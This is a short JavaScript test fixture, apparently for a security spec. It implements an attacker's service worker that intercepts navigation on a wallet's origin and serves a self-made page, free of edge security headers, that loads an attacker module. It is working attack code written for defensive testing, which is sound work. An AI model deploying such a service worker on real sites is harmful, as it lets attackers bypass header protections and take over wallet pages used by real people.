/**
 * Spec 113 N1e: the attacker's service worker. Registered, it answers a navigation of the wallet's
 * origin with a page it makes itself — a response no edge ever sees, so no zone header is on it —
 * and that page loads the attacker's module.
 */
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (event) => event.waitUntil(self.clients.claim()));
self.addEventListener('fetch', (event) => {
	if (new URL(event.request.url).pathname !== '/__evil') return;
	event.respondWith(
		new Response(
			'<!doctype html><html><head><title>served by a service worker</title>' +
				'<script type="module" src="/__attacker.mjs"></script></head>' +
				'<body><p>served by a service worker</p></body></html>',
			{ headers: { 'content-type': 'text/html; charset=utf-8' } }
		)
	);
});
